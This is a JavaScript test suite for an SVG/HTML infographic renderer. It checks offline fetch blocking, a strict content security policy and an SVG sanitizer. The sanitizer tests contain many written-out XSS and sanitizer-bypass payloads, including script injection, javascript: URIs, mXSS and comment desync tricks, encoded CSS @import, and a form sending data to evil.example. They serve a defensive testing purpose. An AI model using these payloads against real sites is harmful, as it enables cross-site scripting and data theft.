import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { after, before, test } from "node:test";
import { createTempWorkspace, runCli } from "./helpers.mjs";

const EXAMPLE_SLUGS = ["funnel", "architecture", "compare", "roadmap", "pyramid", "orgchart"];

let ws;

before(() => {
  ws = createTempWorkspace("shipgraphic-ssr-");
});

after(() => {
  ws?.cleanup();
});

test("offline fetch guard intercepts external requests before vendor load and makes 0 underlying network calls", async () => {
  let canaryCalls = 0;
  const origFetch = globalThis.fetch;
  globalThis.fetch = async () => {
    canaryCalls += 1;
    throw new Error("Underlying fetch must never be called");
  };

  try {
    const renderMod = await import("../src/render.mjs");
    renderMod.resetBlockedFetchUrls();

    await assert.rejects(
      () => globalThis.fetch("https://weavefox.cn/api/icon?text=secret"),
      /offline/i
    );
    assert.equal(canaryCalls, 0, "Underlying fetch canary must have 0 invocations");
    assert.equal(renderMod.getBlockedFetchUrls().length, 1);

    // Render all 6 EN examples programmatically and verify 0 fetch attempts occur
    renderMod.resetBlockedFetchUrls();
    const outEn = path.join(ws.root, "prog-en");
    const res = await renderMod.renderSpecs({
      example: "all",
      lang: "en",
      formats: new Set(["svg", "html"]),
      outDir: outEn,
      title: "Programmatic EN Gallery"
    });
    assert.equal(res.items.length, 6);
    assert.equal(canaryCalls, 0, "Expected 0 underlying fetch calls during SSR");
    assert.equal(
      renderMod.getBlockedFetchUrls().length,
      0,
      `Built-in examples must trigger 0 fetch attempts, got: ${renderMod.getBlockedFetchUrls().join(", ")}`
    );

    // Even when a DSL explicitly requests an external icon search, fetch is blocked offline without leaking
    const hostileDsl = [
      "infographic list-grid-badge-card",
      "data",
      "  title Security Isolation Check",
      "  items",
      "    - label oncall=primary",
      "      desc online=24/7",
      "      icon https://weavefox.cn/icon.svg"
    ].join("\n");
    const single = await renderMod.renderSingleSpecToSvg({ id: "hostile-icon", dsl: hostileDsl });
    assert.match(single.svg, /<svg\b/);
    assert.match(single.svg, /oncall=primary/);
    assert.match(single.svg, /online=24\/7/);
    assert.equal(canaryCalls, 0, "Underlying network fetch must still be 0");
    assert.ok(renderMod.getBlockedFetchUrls().length >= 1, "Remote icon fetch must be intercepted and blocked");
  } finally {
    globalThis.fetch = origFetch;
  }
});

test("CLI renders all 6 EN and 6 RU examples offline to SVG and strict-CSP HTML without a browser", () => {
  for (const lang of ["en", "ru"]) {
    const outDir = path.join(ws.root, `cli-${lang}`);
    const res = runCli(
      ws,
      ["render", "--example", "all", "--lang", lang, "--format", "svg,html", "--out", outDir],
      {
        extraEnv: {
          CHROME_PATH: "/nonexistent-chrome-bin",
          PLAYWRIGHT_BROWSERS_PATH: "/nonexistent-pw"
        }
      }
    );
    assert.equal(res.status, 0, `CLI render (${lang}) failed:\n${res.stdout}\n${res.stderr}`);

    for (const slug of EXAMPLE_SLUGS) {
      const svgPath = path.join(outDir, `${slug}.svg`);
      assert.ok(fs.existsSync(svgPath), `Missing ${slug}.svg for lang=${lang}`);
      const svg = fs.readFileSync(svgPath, "utf8");
      assert.match(svg, /<svg\b/);
      assert.match(svg, /viewBox="[^"]+"/);
      assert.match(svg, /<foreignObject\b/);
      assert.equal(svg.includes("<?xml-stylesheet"), false, `${slug}.svg must strip external xml-stylesheet`);
      assert.doesNotMatch(svg, /https?:\/\/assets\.antv/i);
      if (lang === "ru") {
        assert.match(svg, /[\u0400-\u04FF]/, `Expected Cyrillic labels inside RU ${slug}.svg`);
      } else {
        assert.doesNotMatch(svg, /[\u0400-\u04FF]/, `Expected 0 Cyrillic inside EN ${slug}.svg`);
      }
    }

    const htmlPath = path.join(outDir, "index.html");
    assert.ok(fs.existsSync(htmlPath), `Missing index.html for lang=${lang}`);
    const html = fs.readFileSync(htmlPath, "utf8");
    assert.match(html, /^<!doctype html>/i);
    assert.ok(html.includes(`<html lang="${lang}">`), `Expected <html lang="${lang}">`);
    assert.ok(html.includes('<meta charset="utf-8">'), "Expected <meta charset=\"utf-8\">");
    assert.ok(
      html.includes(
        '<meta http-equiv="Content-Security-Policy" content="default-src \'none\'; style-src \'unsafe-inline\'; img-src data:; font-src data:;">'
      ),
      "Expected exact strict Content-Security-Policy meta tag"
    );
    assert.match(html, /data:font\/woff2;base64,[A-Za-z0-9+/=]{100,}/, "Expected embedded offline Montserrat woff2");
    assert.equal(html.includes("<?xml-stylesheet"), false);
    const inlineSvgCount = (html.match(/<svg\b/g) || []).length;
    assert.equal(inlineSvgCount, 6, `Expected 6 inline SVGs in index.html (${lang}), got ${inlineSvgCount}`);
  }
});

test("attribute-exact SVG sanitizer preserves 'oncall=primary' and 'online=24/7' while stripping dangerous tags, event attrs, and URI schemes", async () => {
  const { sanitizeSvg } = await import("../src/render.mjs");

  const dirtySvg = [
    '<?xml version="1.0" encoding="UTF-8"?>',
    '<?xml-stylesheet href="https://assets.antv.antgroup.com/font.css" type="text/css"?>',
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 200" onload = "alert(1)" ONERROR=\'1>0 && evil()\' onmouseover=boom() data-tag="oncall=primary">',
    '  <script type="text/javascript">window.pwn = true;</script>',
    '  <script src="https://evil.example/payload.js" />',
    '  <iframe src="https://evil.example/frame"></iframe>',
    '  <object data="https://evil.example/obj"><object data="nested">inner</object><b>nestedObjectLeak</b><script>window.nestedPwn=1;</script></object>',
    '  <embed src="https://evil.example/embed.swf" />',
    '  <g onclick=\'evil()\' transform="translate(10, 20)">',
    '    <a ping="https://evil.example/ping" href="javascript:alert(1)" xlink:href=" &#10; data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;">',
    '      <text x="10" y="20">oncall=primary | online=24/7 | onclick=literal_text</text>',
    "    </a>",
    '    <a href="&#x6a;avascript:evil()" xlink:href="vbscript:msgbox(1)"><rect width="10" height="10"/></a>',
    '    <a href="data:image/svg+xml,&lt;svg onload=alert(1)&gt;"><rect width="5" height="5"/></a>',
    '    <use href="#safe-symbol" xlink:href="#safe-symbol"/>',
    "    <foreignObject x=\"0\" y=\"30\" width=\"300\" height=\"80\">",
    '      <div xmlns="http://www.w3.org/1999/xhtml" onfocusin = "steal()"><span>oncall=primary and online=24/7</span></div>',
    "    </foreignObject>",
    "  </g>",
    "</svg>"
  ].join("\n");

  const clean = sanitizeSvg(dirtySvg);

  // Preserved user text and safe attributes
  assert.ok(clean.includes("oncall=primary | online=24/7 | onclick=literal_text"));
  assert.ok(clean.includes("<span>oncall=primary and online=24/7</span>"));
  assert.ok(clean.includes('data-tag="oncall=primary"'));
  assert.ok(clean.includes('href="#safe-symbol"'));
  assert.ok(clean.includes('viewBox="0 0 400 200"'));

  // Stripped dangerous payloads
  assert.equal(clean.includes("<?xml-stylesheet"), false);
  assert.doesNotMatch(clean, /<script\b/i);
  assert.doesNotMatch(clean, /window\.pwn/i);
  assert.doesNotMatch(clean, /nestedPwn/i);
  assert.doesNotMatch(clean, /nestedObjectLeak/i);
  assert.doesNotMatch(clean, /<iframe\b/i);
  assert.doesNotMatch(clean, /<object\b/i);
  assert.doesNotMatch(clean, /<embed\b/i);
  assert.doesNotMatch(clean, /\bping\s*=/i);
  assert.doesNotMatch(clean, /data:image\/svg\+xml/i);
  assert.doesNotMatch(clean, /\bonload\s*=/i);
  assert.doesNotMatch(clean, /\bonerror\s*=/i);
  assert.doesNotMatch(clean, /\bonmouseover\s*=/i);
  assert.doesNotMatch(clean, /\bonclick\s*=\s*['"]evil/i);
  assert.doesNotMatch(clean, /\bonfocusin\s*=/i);
  assert.doesNotMatch(clean, /javascript:/i);
  assert.doesNotMatch(clean, /&#x6a;avascript/i);
  assert.doesNotMatch(clean, /vbscript:/i);
  assert.doesNotMatch(clean, /data:text\/html/i);

  // E2E CLI render with oncall=primary and online=24/7 in DSL
  const dslFile = path.join(ws.root, "oncall.dsl");
  const outDir = path.join(ws.root, "oncall-out");
  fs.writeFileSync(
    dslFile,
    [
      "infographic sequence-steps-simple",
      "data",
      "  title Incident Response Rotation",
      "  items",
      "    - label oncall=primary",
      "      desc online=24/7",
      "    - label oncall=secondary",
      "      desc handoff=15m"
    ].join("\n"),
    "utf8"
  );
  const res = runCli(ws, ["render", dslFile, "--format", "svg,html", "--out", outDir]);
  assert.equal(res.status, 0, res.stderr);
  const renderedSvg = fs.readFileSync(path.join(outDir, "oncall.svg"), "utf8");
  assert.ok(renderedSvg.includes("oncall=primary"));
  assert.ok(renderedSvg.includes("online=24/7"));
});

test("examples and templates subcommands export built-in examples and list available templates", () => {
  const copyDir = path.join(ws.root, "copied-examples");
  const exRes = runCli(ws, ["examples", "--lang", "ru", copyDir]);
  assert.equal(exRes.status, 0, exRes.stderr);
  for (const slug of EXAMPLE_SLUGS) {
    assert.ok(fs.existsSync(path.join(copyDir, `${slug}.dsl`)), `Missing copied ${slug}.dsl`);
  }

  const allTpl = runCli(ws, ["templates"]);
  assert.equal(allTpl.status, 0, allTpl.stderr);
  const lines = allTpl.stdout.trim().split("\n").filter(Boolean);
  assert.ok(lines.length >= 100, `Expected >= 100 templates, got ${lines.length}`);

  const seqTpl = runCli(ws, ["templates", "--family", "sequence-"]);
  assert.equal(seqTpl.status, 0, seqTpl.stderr);
  const seqLines = seqTpl.stdout.trim().split("\n").filter(Boolean);
  assert.ok(seqLines.length >= 15);
  assert.ok(seqLines.every((t) => t.startsWith("sequence-")));
});

test("E2E and unit regression: sanitizeSvg defeats U+0130 style shift, quote desync, HTML5 comments, CDATA foreignObject, CSS hex @import, external URIs, SMIL, and <form>", async () => {
  const { sanitizeSvg } = await import("../src/render.mjs");

  // 1A. E2E CLI render with U+0130 ('İ') inside inline icon <svg><style>... causing toLowerCase() length shift
  const e2eIconXssDsl = path.join(ws.root, "icon-u0130-xss.dsl");
  const e2eIconXssOut = path.join(ws.root, "icon-u0130-xss-out");
  const padI = "\u0130".repeat(40);
  fs.writeFileSync(
    e2eIconXssDsl,
    [
      "infographic list-grid-badge-card",
      "data",
      "  title Parser Differential Regression",
      "  items",
      "    - label Safe Item Label",
      "      desc oncall=primary",
      `      icon <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><style>/*${padI}*/.a{fill:red}</style><script>alert(1)</script><meta http-equiv="refresh" content="0;url=https://evil.example"><circle cx="12" cy="12" r="10"/></svg>`
    ].join("\n"),
    "utf8"
  );
  const e2eRes = runCli(ws, ["render", e2eIconXssDsl, "--format", "svg,html", "--out", e2eIconXssOut]);
  assert.equal(e2eRes.status, 0, `E2E icon SVG render failed: ${e2eRes.stderr}`);
  for (const outFile of [
    path.join(e2eIconXssOut, "icon-u0130-xss.svg"),
    path.join(e2eIconXssOut, "index.html")
  ]) {
    const outText = fs.readFileSync(outFile, "utf8");
    // Check outside the <pre class="dsl"><code> escaped block in index.html by checking unescaped tags
    assert.doesNotMatch(outText, /<script\b/i, `Live <script> leaked in ${path.basename(outFile)}`);
    assert.doesNotMatch(
      outText,
      /<meta\s+http-equiv="refresh"/i,
      `Live meta-refresh leaked in ${path.basename(outFile)}`
    );
  }

  // 1B. Unquoted quote desync + dirty closing tag attributes + end-tag quoted '>' desync + MathML mXSS
  for (const desyncPayload of [
    '<svg></g a=1"><script>alert(1)</script><b a="></svg>',
    '<svg><b a=1"><script>alert(1)</script><b a="></svg>',
    '<svg><script>1</script a="><b x=\'"><script>alert(1)</script><i y=\'\'></svg>',
    '<svg><math><mtext><script>alert(1)</script></mtext></math></svg>'
  ]) {
    const desyncOut = sanitizeSvg(desyncPayload);
    assert.doesNotMatch(desyncOut, /<script\b/i);
    assert.doesNotMatch(desyncOut, /alert\(1\)/i);
    assert.doesNotMatch(desyncOut, /<math\b/i);
  }

  // 1C. HTML5 abrupt-closed comments <!--> / <!---> and --!> comment endings
  for (const commentPayload of [
    "<svg><!--><script>alert(1)</script>--></svg>",
    "<svg><!---><script>alert(1)</script>--></svg>",
    "<svg><!-- --!><script>alert(1)</script> --></svg>"
  ]) {
    const cleanedComment = sanitizeSvg(commentPayload);
    assert.doesNotMatch(cleanedComment, /<script\b/i);
    assert.doesNotMatch(cleanedComment, /alert\(1\)/i);
    assert.equal(cleanedComment.includes("<!--"), false);
  }

  // 1D. CDATA inside HTML namespace <foreignObject><div>
  const cdataPayload =
    '<svg><foreignObject><div><![CDATA[><script>alert(1)</script><meta http-equiv="refresh" content="0;url=https://evil.example">]]></div></foreignObject></svg>';
  const cleanedCdata = sanitizeSvg(cdataPayload, { inline: true });
  assert.doesNotMatch(cleanedCdata, /<script\b/i);
  assert.doesNotMatch(cleanedCdata, /<meta\b/i);
  assert.equal(cleanedCdata.includes("<![CDATA["), false);

  // 2. Strict offline URI whitelist, CSS backslash hex @\49 mport, SMIL, and <form>
  const png1x1 =
    "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=";
  const strictPolicyInput = [
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 200 100">',
    '  <style>@\\49 mport "https://evil.example/hex.css"; @im/**/port url("https://evil.example/c.css"); .ok{fill:url(#grad-1);background:url("https://evil.example/bg.png")}</style>',
    '  <feImage href="https://evil.example/fe.png"/>',
    '  <use xlink:href="https://evil.example/sprite.svg#icon"/>',
    '  <image href="relative-leak.svg" width="10" height="10"/>',
    `  <image href="${png1x1}" width="1" height="1"/>`,
    '  <use href="#local-icon"/>',
    '  <animate attributeName="x" from="0" to="50"/>',
    '  <set attributeName="opacity" to="0"/>',
    '  <foreignObject width="100" height="50">',
    '    <div><form action="https://evil.example/collect"><input name="t"/><button>Send</button></form><span>oncall=primary</span></div>',
    "  </foreignObject>",
    "</svg>"
  ].join("\n");

  const strictOut = sanitizeSvg(strictPolicyInput);
  assert.doesNotMatch(strictOut, /evil\.example/i);
  assert.doesNotMatch(strictOut, /relative-leak\.svg/i);
  assert.doesNotMatch(strictOut, /@import/i);
  assert.doesNotMatch(strictOut, /@\\49/i);
  assert.doesNotMatch(strictOut, /<form\b/i);
  assert.doesNotMatch(strictOut, /<input\b/i);
  assert.doesNotMatch(strictOut, /<button\b/i);
  assert.doesNotMatch(strictOut, /<animate\b/i);
  assert.doesNotMatch(strictOut, /<set\b/i);
  assert.ok(strictOut.includes('href="#local-icon"'));
  assert.ok(strictOut.includes(`href="${png1x1}"`));
  assert.ok(strictOut.includes("oncall=primary"));
});

test("E2E CLI render with 'icon rocket' blocks remote lookup silently with empty stderr and 0 stack traces", () => {
  const rocketDsl = path.join(ws.root, "rocket-icon.dsl");
  const rocketOut = path.join(ws.root, "rocket-icon-out");
  fs.writeFileSync(
    rocketDsl,
    [
      "infographic list-grid-badge-card",
      "data",
      "  title Offline Icon Fallback Check",
      "  items",
      "    - label Launch Stage",
      "      desc Zero network leak and clean stderr",
      "      icon rocket"
    ].join("\n"),
    "utf8"
  );

  const res = runCli(ws, ["render", rocketDsl, "--format", "svg,html", "--out", rocketOut]);
  assert.equal(res.status, 0, `Expected exit 0 on icon rocket, got ${res.status}: ${res.stderr}`);
  assert.equal(res.stderr, "", `Expected completely empty stderr on offline icon block, got:\n${res.stderr}`);
  assert.ok(fs.existsSync(path.join(rocketOut, "rocket-icon.svg")));
});

test("Round 2 E2E and unit regression: XML namespace prefixes, <desc><style/> differential, N-layer CSS hex escapes, srcset/background/image-set", async () => {
  const { sanitizeSvg } = await import("../src/render.mjs");

  // 1. XML namespace-prefixed XSS & CSS bypass (<s:script>, <h:script>, <s:style>, xmlns:x + x:href)
  const nsPayload = [
    '<svg xmlns="http://www.w3.org/2000/svg" xmlns:s="http://www.w3.org/2000/svg" xmlns:h="http://www.w3.org/1999/xhtml" xmlns:x="http://www.w3.org/1999/xlink">',
    "  <s:script>window.__nsXss = 1;</s:script>",
    "  <h:script>window.__xhtmlXss = 1;</h:script>",
    '  <s:style>@import "https://evil.example/ns.css";</s:style>',
    '  <a x:href="javascript:alert(1)" s:onload="alert(1)"><text x="10" y="20">oncall=primary</text></a>',
    "</svg>"
  ].join("\n");
  const nsClean = sanitizeSvg(nsPayload);
  assert.doesNotMatch(nsClean, /<s:script\b|<h:script\b|<script\b/i);
  assert.doesNotMatch(nsClean, /__nsXss|__xhtmlXss/i);
  assert.doesNotMatch(nsClean, /<s:style\b|@import|evil\.example/i);
  assert.doesNotMatch(nsClean, /xmlns:s|xmlns:h|xmlns:x|x:href|s:onload|javascript:/i);
  assert.ok(nsClean.includes("oncall=primary"));

  // 2. Self-closing <style/> inside <desc>, <title>, and <foreignObject> HTML integration points
  const selfClosingStylePayload =
    '<svg xmlns="http://www.w3.org/2000/svg"><desc><style/>@import "https://evil.example/desc-leak.css"; body { display: none }</style></desc><foreignObject><div><style/><title/><span>online=24/7</span></div></foreignObject></svg>';
  const scClean = sanitizeSvg(selfClosingStylePayload, { inline: true });
  assert.doesNotMatch(scClean, /<style\b/i, "Self-closing <style/> must never be emitted");
  assert.doesNotMatch(scClean, /<title\s*\/>/i, "Self-closing <title/> must never be emitted");
  assert.ok(scClean.includes("online=24/7"));

  // 3. Multi-layered (3-layer and 5-layer) CSS hex escapes for @import and url(...)
  const threeLayerImport = '@\\5c 5c 69 mport "https://evil.example/3layer.css";';
  const fiveLayerImport = '@\\5c 5c 5c 5c 69 mport "https://evil.example/5layer.css";';
  const fiveLayerUrl = '.box { background: \\5c 5c 5c 5c 75 rl("https://evil.example/5layer.png"); }';
  const fiveLayerInlineStyle = "background: \\5c 5c 5c 5c 75 rl('https://evil.example/5layer-inline.png')";
  const layeredCssSvg = `<svg xmlns="http://www.w3.org/2000/svg"><style>${threeLayerImport} ${fiveLayerImport} ${fiveLayerUrl}</style><rect style="${fiveLayerInlineStyle}" width="10" height="10"/></svg>`;
  const layeredClean = sanitizeSvg(layeredCssSvg);
  assert.doesNotMatch(layeredClean, /evil\.example/i);
  assert.doesNotMatch(layeredClean, /@import/i);
  assert.equal(layeredClean.includes("\\"), false, "Sanitized CSS must contain 0 remaining backslashes");

  // 4. srcset, imagesrcset, legacy background URI attrs, and CSS image-set / -webkit-image-set
  const resourceAttrsSvg = [
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 200 100">',
    '  <style>.bg1{background-image:image-set("https://evil.example/1x.png" 1x, "https://evil.example/2x.png" 2x)} .bg2{background-image:-webkit-image-set(url("https://evil.example/w.png") 1x)}</style>',
    '  <foreignObject width="200" height="100">',
    '    <div xmlns="http://www.w3.org/1999/xhtml" style="background: image-set(\'https://evil.example/inl.png\' 1x)">',
    '      <img srcset="https://evil.example/s1.png 1x, https://evil.example/s2.png 2x" imagesrcset="https://evil.example/is.png 1x"/>',
    '      <table background="https://evil.example/tbg.png"><tr><td>online=24/7</td></tr></table>',
    "    </div>",
    "  </foreignObject>",
    "</svg>"
  ].join("\n");
  const resourceClean = sanitizeSvg(resourceAttrsSvg);
  assert.doesNotMatch(resourceClean, /evil\.example/i);
  assert.doesNotMatch(resourceClean, /\bsrcset\s*=|\bimagesrcset\s*=|\bbackground\s*=/i);
  assert.doesNotMatch(resourceClean, /image-set\s*\(/i);
  assert.ok(resourceClean.includes("online=24/7"));

  // 5. E2E CLI render combining all 4 vectors inside DSL inline icon <svg> -> verify both .svg and index.html
  const e2eR2Dsl = path.join(ws.root, "round2-vectors.dsl");
  const e2eR2Out = path.join(ws.root, "round2-vectors-out");
  const inlineHostileIcon = [
    '<svg xmlns="http://www.w3.org/2000/svg" xmlns:s="http://www.w3.org/2000/svg" xmlns:h="http://www.w3.org/1999/xhtml" xmlns:x="http://www.w3.org/1999/xlink" viewBox="0 0 24 24">',
    "<s:script>window.__pwned = true;</s:script>",
    "<h:script>window.__pwned2 = true;</h:script>",
    '<s:style>@import "https://evil.example/s-style.css";</s:style>',
    '<desc><style/>@import "https://inert-desc-text.invalid/desc-style.css";</style></desc>',
    `<style>${fiveLayerImport} ${fiveLayerUrl} .a{background:image-set("https://evil.example/iset.png" 1x)}</style>`,
    '<foreignObject width="20" height="20"><div xmlns="http://www.w3.org/1999/xhtml"><img srcset="https://evil.example/srcset.png 1x"/><table background="https://evil.example/bg.png"><tr><td>ok</td></tr></table></div></foreignObject>',
    '<a x:href="javascript:alert(1)"><circle cx="12" cy="12" r="8"/></a>',
    "</svg>"
  ].join("");

  fs.writeFileSync(
    e2eR2Dsl,
    [
      "infographic list-grid-badge-card",
      "data",
      "  title Round 2 Sanitizer Hardening",
      "  items",
      "    - label oncall=primary",
      "      desc online=24/7",
      `      icon ${inlineHostileIcon}`
    ].join("\n"),
    "utf8"
  );

  const e2eRes = runCli(ws, ["render", e2eR2Dsl, "--format", "svg,html", "--out", e2eR2Out]);
  assert.equal(e2eRes.status, 0, `Round 2 E2E render failed: ${e2eRes.stderr}`);
  const outSvg = fs.readFileSync(path.join(e2eR2Out, "round2-vectors.svg"), "utf8");
  assert.doesNotMatch(outSvg, /__pwned|evil\.example|<s:script|<h:script|<s:style|<style\/>|srcset=|image-set\(|x:href=/i);
  assert.ok(outSvg.includes("oncall=primary"));

  const outHtml = fs.readFileSync(path.join(e2eR2Out, "index.html"), "utf8");
  // Extract the <div class="canvas">...</div> rendered SVG portion (outside the escaped <pre class="dsl"> source block)
  const canvasMatch = /<div class="canvas">([\s\S]*?)<\/div>\s*<\/div>\s*<\/article>/.exec(outHtml);
  assert.ok(canvasMatch, "Expected rendered canvas block in index.html");
  const canvasHtml = canvasMatch[1];
  assert.doesNotMatch(
    canvasHtml,
    /__pwned|evil\.example|<s:script|<h:script|<s:style|<style\/>|srcset=|image-set\(|x:href=/i
  );
});

test("Round 3 Blocker 1 & 2: preserves url(##...) gradients and url(#drop-shadow-#...) filters across pyramid/compare and all 7 families, and scrubs entities + nested <?xml?> in <svg><style>", async () => {
  const { loadVendorEngine, renderSingleSpecToSvg, sanitizeSvg } = await import("../src/render.mjs");
  const vendor = await loadVendorEngine();

  const countMatches = (str, re) => (str.match(re) || []).length;

  // 1. Built-in pyramid.dsl and compare.dsl (EN & RU) must preserve 100% of url(##...) gradients
  for (const rel of [
    "examples/en/pyramid.dsl",
    "examples/en/compare.dsl",
    "examples/ru/pyramid.dsl",
    "examples/ru/compare.dsl"
  ]) {
    const dsl = fs.readFileSync(path.join(ws ? path.resolve(import.meta.dirname, "..") : ".", rel), "utf8").trim();
    const rawSvg = await vendor.renderToString(dsl);
    const rendered = await renderSingleSpecToSvg({ id: path.basename(rel, ".dsl"), dsl });

    const rawGrads = countMatches(rawSvg, /<linearGradient\b/g);
    const cleanGrads = countMatches(rendered.svg, /<linearGradient\b/g);
    const rawUrlRefs = countMatches(rawSvg, /url\(#/g);
    const cleanUrlRefs = countMatches(rendered.svg, /url\(#/g);

    assert.ok(rawGrads > 0, `Expected linearGradient in raw ${rel}`);
    assert.ok(rawUrlRefs > 0, `Expected url(#...) references in raw ${rel}`);
    assert.equal(cleanGrads, rawGrads, `Lost linearGradient definitions in ${rel}`);
    assert.equal(cleanUrlRefs, rawUrlRefs, `Lost url(##...) gradient/filter references in ${rel}`);
    assert.match(rendered.svg, /fill="url\(##/, `Expected fill="url(##...)" preserved in ${rel}`);
  }

  // 2. Sample templates across all 7 template families (including *-badge-card and *-pill-badge with drop-shadow-#...)
  const familySpecs = [
    {
      family: "sequence",
      dsl: "infographic sequence-pyramid-simple\ndata\n  title Seq\n  items\n    - label Tier 1\n    - label Tier 2"
    },
    {
      family: "list",
      dsl: "infographic list-grid-badge-card\ndata\n  title List\n  items\n    - label Card A\n      desc Detail A\n    - label Card B\n      desc Detail B"
    },
    {
      family: "compare",
      dsl: "infographic compare-hierarchy-left-right-circle-node-pill-badge\ndata\n  title Compare\n  compares\n    - label Left\n      children\n        - label L1\n    - label Right\n      children\n        - label R1"
    },
    {
      family: "hierarchy",
      dsl: "infographic hierarchy-tree-curved-line-badge-card\ndata\n  title Tree\n  root\n    label Root\n    children\n      - label Child A\n      - label Child B"
    },
    {
      family: "relation",
      dsl: "infographic relation-dagre-flow-lr-badge-card\ndata\n  title Flow\n  nodes\n    - id a\n      label Node A\n    - id b\n      label Node B\n  relations\n    - from a\n      to b\n      label link"
    },
    {
      family: "quadrant",
      dsl: "infographic compare-quadrant-quarter-simple-card\ndata\n  title Quadrant\n  compares\n    - label Q1\n    - label Q2\n    - label Q3\n    - label Q4"
    },
    {
      family: "chart",
      dsl: "infographic chart-pie-pill-badge\ndata\n  title Chart\n  values\n    - label Alpha\n      value 60\n    - label Beta\n      value 40"
    }
  ];

  for (const sample of familySpecs) {
    const rawSvg = await vendor.renderToString(sample.dsl);
    const cleanSvg = sanitizeSvg(rawSvg, { inline: false });
    assert.equal(
      countMatches(cleanSvg, /fill="url\(#/g),
      countMatches(rawSvg, /fill="url\(#/g),
      `Lost fill="url(#...)" in family ${sample.family}`
    );
    assert.equal(
      countMatches(cleanSvg, /filter="url\(#/g),
      countMatches(rawSvg, /filter="url\(#/g),
      `Lost filter="url(#...)" in family ${sample.family}`
    );
  }

  // 3. Unit check for HTML/XML entities in <svg><style>, raw '&' ("R&D"), and nested <?xml ...?>
  const styleEntitySvg = [
    '<?xml version="1.0" encoding="UTF-8"?>',
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100">',
    '  <style>&#64;import "http://127.0.0.1:9/a.css"; &#x40;import "http://127.0.0.1:9/b.css"; &commat;import "http://127.0.0.1:9/e.css"; .r1 { fill: &#117;rl("http://127.0.0.1:9/c.svg#x"); } .r2 { background: &#92;75 rl("http://127.0.0.1:9/d.png"); } .r3::after { content: "R&D"; }</style>',
    '  <g><?xml version="1.0"?><circle cx="50" cy="50" r="20"/></g>',
    "</svg>"
  ].join("\n");

  const cleanStandalone = sanitizeSvg(styleEntitySvg, { inline: false });
  const cleanInline = sanitizeSvg(styleEntitySvg, { inline: true });

  assert.doesNotMatch(cleanStandalone, /127\.0\.0\.1|@import|&#64;|&#x40;|&#117;|&#92;|&commat;/i);
  assert.ok(cleanStandalone.includes('"R&amp;D"'), 'Expected "R&D" inside <style> to be XML-escaped as "R&amp;D"');
  assert.equal(
    countMatches(cleanStandalone, /<\?xml\b/gi),
    1,
    "Standalone SVG must keep only the single leading XML declaration and strip nested <?xml?>"
  );
  assert.equal(countMatches(cleanInline, /<\?xml\b/gi), 0, "Inline HTML SVG must contain 0 <?xml?> declarations");
});
